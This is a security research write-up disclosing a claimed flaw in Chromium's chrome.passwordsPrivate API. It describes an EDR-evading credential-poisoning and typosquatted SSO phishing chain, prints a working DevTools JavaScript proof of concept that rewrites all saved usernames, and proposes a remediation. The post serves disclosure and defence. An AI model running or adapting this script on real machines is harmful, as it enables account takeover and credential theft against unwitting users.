---
title: "Bypassing EDR via Silent Credential Poisoning in Chromium"
date: "2026-05-04"
---

Modern enterprise security relies heavily on Endpoint Detection and Response (EDR) solutions to monitor anomalous process behavior, unknown binaries, and suspicious network traffic. When an attacker gains temporary local access to an enterprise workstation, their immediate goal is often lateral movement or data exfiltration. However, traditional techniques—such as extracting the `Login Data` SQLite file or dropping custom credential-stealing executables—are noisy and almost guaranteed to trigger EDR alerts.

In our recent research into Chromium's internal APIs, we discovered a logical flaw in the `chrome.passwordsPrivate` API. This flaw allows a local attacker to silently read and modify saved credentials without triggering any OS-level authentication prompts. By leveraging this API via Developer Tools, an attacker can effectively "Live off the Land" (LotL), utilizing the legitimate `chrome.exe` process to bypass EDR heuristics and establish a persistent, stealthy vector for Account Takeover (ATO).

## The Missing Gate

When a user attempts to view, copy, modify, or delete a saved password via the standard Chrome Password Manager UI (`chrome://password-manager`), Chrome correctly enforces an OS-level re-authentication check (e.g., Windows Hello, macOS TouchID). This serves as a vital defense-in-depth measure against unauthorized local access (the classic "lunchtime attacker" scenario).

However, our analysis revealed that this authentication gate is strictly implemented in the UI layer. The underlying Private API, `chrome.passwordsPrivate`, does not independently enforce this authentication requirement. 

If an attacker with temporary physical access opens DevTools directly on the `chrome://password-manager` page, they are injected into an environment with the necessary privileges to invoke these APIs directly, bypassing the UI's OS-authentication checks entirely.

## Living off the Land: Bypassing EDR

While local physical access is generally considered outside Chrome's core threat model, this specific bypass presents a novel and severe threat in Enterprise environments. 

By leveraging DevTools to execute the `changeCredential` API, the attacker utilizes the legitimate `chrome.exe` process to modify its own expected data structures. From an EDR perspective, this looks like normal browser activity:

*   **No new processes are spawned:** Everything happens within the existing `chrome.exe` memory space.
*   **No suspicious filesystem access occurs:** Chrome is expected to perform frequent writes to its own internal databases.
*   **No anomalous network traffic is generated:** The compromise phase is entirely local.

## Constructing the Attack Chain

Instead of extracting the password locally—which still presents an exfiltration challenge—the attacker can *poison* the credential to set up a targeted phishing attack. 

Consider an enterprise relying on a Single Sign-On (SSO) service with Home Realm Discovery (HRD). The attack chain unfolds as follows:

1.  **The Poisoning:** The attacker modifies the saved `username` for the sensitive enterprise application. For example, changing `user@microsoft.com` to a typosquatted domain they control: `user@mircosoft.com`.
2.  **The Wait:** The attacker leaves the machine. No alarms are triggered.
3.  **The Trap:** Later, the legitimate user navigates to the enterprise service.
4.  **The Pivot:** The service relies on HRD to determine the Identity Provider (IdP). Because the browser autofills the poisoned username (`user@mircosoft.com`), the service redirects the user to the attacker's registered, typosquatted IdP domain (e.g., `mircosoft.okta.com`).
5.  **The Capture:** The user, assuming their session has simply expired, enters their original, highly-privileged password into the attacker's pixel-perfect IdP clone.

The attacker has successfully exfiltrated the credentials remotely. By leveraging the user to initiate the network traffic, they have completely bypassed local network monitoring and EDR.

### Proof of Concept

To demonstrate this, an attacker can simply execute the following JavaScript payload in the DevTools console of the `chrome://password-manager` page. This script modifies saved credentials without ever triggering an OS authentication prompt.

```javascript
// Retrieve the password list
async function getPasswords() {
  const passwordList = await chrome.passwordsPrivate.getSavedPasswordList();
  return passwordList;
}

// Poison the username for all saved credentials
async function poisonCredentials(newUsername) {
  console.log("Fetching passwords to poison...");
  const passwords = await getPasswords();

  if (passwords && passwords.length > 0) {
    for (const credential of passwords) {
      credential.username = newUsername;
      
      // Save the updated credential via the unprotected API
      await chrome.passwordsPrivate.changeCredential(credential);
      console.log(`Poisoned credential ID: ${credential.id}`);
    }
    console.log("Attack payload executed successfully.");
  }
}

// Execute the attack
poisonCredentials('user@mircosoft.com');
```

Once executed, the passwords in the UI update immediately. No Windows Hello or OS password prompt is presented to the user.

## Conclusion and Remediation

This vulnerability highlights the critical importance of implementing security controls at the lowest possible layer. While UI-level checks improve the user experience, they cannot be relied upon as security boundaries against an attacker capable of interacting with underlying APIs.

**Proposed Remediation:**
The `chrome.passwordsPrivate` API handlers in the browser process (C++) must validate that a recent, successful OS re-authentication event has occurred for the current session *before* fulfilling state-modifying requests (such as `changeCredential`, `removeCredential`, or `getPlaintextPassword`). If no recent authentication is cached, the API itself must trigger the OS prompt natively or return an error requiring the UI to initiate the prompt.
